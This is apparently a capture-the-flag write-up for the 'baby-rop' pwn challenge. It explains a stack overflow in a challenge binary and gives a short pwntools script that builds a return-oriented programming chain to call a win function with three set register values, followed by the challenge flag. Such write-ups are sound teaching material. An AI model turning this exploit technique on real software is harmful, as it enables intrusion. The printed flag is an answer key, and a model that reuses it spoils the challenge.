---
title: "SSL CTF 2026 — baby-rop"
date: "2026-11-28"
tags: ["ssl-ctf-2026", "pwn", "rop", "buffer-overflow"]
excerpt: "Same overflow as baby-pwn, but the win function wants three magic arguments — and the binary conveniently exports exactly the pop gadgets you need."
---

> **SSL CTF 2026 · Pwn · medium · 150 pts**

## Summary

`read_token` overflows a `0x40` buffer (offset 72, no canary, no PIE). The win function `grant_access(a,b,c)` only prints the flag when `a=0x1337, b=0xc0ffee, c=0xdeadbeef`, and the binary exports single-register `pop` gadgets — a tidy ROP chain.

## Solution

### Step 1: Map gadgets and build the chain

- `grant_access 0x4011b1` — prints `flag.txt` iff `rdi=0x1337, rsi=0xc0ffee, rdx=0xdeadbeef`.
- `helper_a 0x40131f` = `pop rdi; ret`, `helper_b 0x401321` = `pop rsi; ret`, `helper_c 0x401323` = `pop rdx; ret`, `helper_d 0x401325` = `ret` (alignment).

```python
#!/usr/bin/env python3
from pwn import *
pop_rdi, pop_rsi, pop_rdx, ret, grant = 0x40131f,0x401321,0x401323,0x401325,0x4011b1
chain  = b"A"*72
chain += p64(pop_rdi) + p64(0x1337)
chain += p64(pop_rsi) + p64(0xc0ffee)
chain += p64(pop_rdx) + p64(0xdeadbeef)
chain += p64(ret) + p64(grant)
io = remote("CHALLENGE_HOST", 20002)
io.sendline(chain); io.stream()
```

## Flag

```
SSL_CTF{c4ll1ngc0nv3nt10n}
```

## Files

- [baby-rop](/ctf/ssl-ctf/baby-rop/baby-rop)
